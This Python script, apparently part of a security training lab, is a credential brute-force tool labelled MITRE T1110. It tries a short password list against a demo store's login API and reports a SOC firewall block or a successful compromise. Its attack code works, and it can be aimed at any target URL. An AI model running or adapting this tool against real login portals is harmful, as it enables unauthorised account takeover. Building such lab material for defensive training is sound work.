#!/usr/bin/env python3
"""
Attacker Tool 2: High-Speed Credential Brute Force Attacker
===========================================================
Simulates MITRE ATT&CK T1110: Credential Access / Password Guessing.
Launches rapid authentication attempts against the login portal.
"""

import argparse
import time
import requests

PASSWORDS = [
    "123456",
    "password",
    "admin123",
    "letmein",
    "qwerty",
    "welcome2026",
    "hunter2",
    "dragon",
    "AdminPass2026!",  # Correct admin password
]


def main():
    parser = argparse.ArgumentParser(description="Attacker Brute Force Tool (T1110)")
    parser.add_argument("--target", default="http://localhost:5000", help="Target ApexMart URL (e.g. http://192.168.1.50:5000)")
    parser.add_argument("--user", default="admin", help="Target username to attack (default: admin)")
    parser.add_argument("--delay", type=float, default=0.2, help="Delay between attempts in seconds")
    args = parser.parse_args()

    target = args.target.rstrip("/")
    login_url = f"{target}/api/auth/login"

    print("\n" + "=" * 65)
    print(" 🦹 ATTACKER TOOLKIT // 2. CREDENTIAL BRUTE FORCE")
    print(f" Target Endpoint: {login_url}")
    print(f" Target Account:  {args.user}")
    print(" MITRE ATT&CK:    T1110 (Brute Force / Password Guessing)")
    print("=" * 65 + "\n")

    attempt_count = 0
    compromised = False

    for password in PASSWORDS:
        attempt_count += 1
        payload = {"username": args.user, "password": password}

        try:
            resp = requests.post(
                login_url,
                json=payload,
                headers={"Accept": "application/json"},
                timeout=4,
            )

            # Check if active firewall has quarantined our IP!
            if resp.status_code == 403:
                print(f"\n [🚫] ATTACK HALTED -- HTTP 403 FORBIDDEN")
                print(f"      Our IP address was QUARANTINED by CyberDefense Active Firewall!")
                print(f"      Response from target: {resp.text[:120]}")
                print("\n" + "=" * 65)
                print(" [✓] Live Containment Confirmed: The SOC analyst blocked your IP in real time.")
                print("=" * 65 + "\n")
                return

            if resp.status_code == 200:
                print(f"  [+] Attempt {attempt_count:02d}: \033[92mSUCCESS\033[0m -> Password is '{password}'!")
                compromised = True
                break
            else:
                print(f"  [-] Attempt {attempt_count:02d}: FAILED  -> '{password}' (HTTP {resp.status_code})")

        except requests.exceptions.RequestException as e:
            print(f"  [!] Attempt {attempt_count:02d}: Network error: {e}")

        time.sleep(args.delay)

    print("\n" + "=" * 65)
    if compromised:
        print(f" [★] COMPROMISED: Account '{args.user}' credentials cracked successfully!")
        print("     CyberDefense SOC should now flag a CRITICAL Alert (Account Compromise)!")
    else:
        print(f" [!] Completed {attempt_count} attempts without cracking credentials.")
    print("=" * 65 + "\n")


if __name__ == "__main__":
    main()

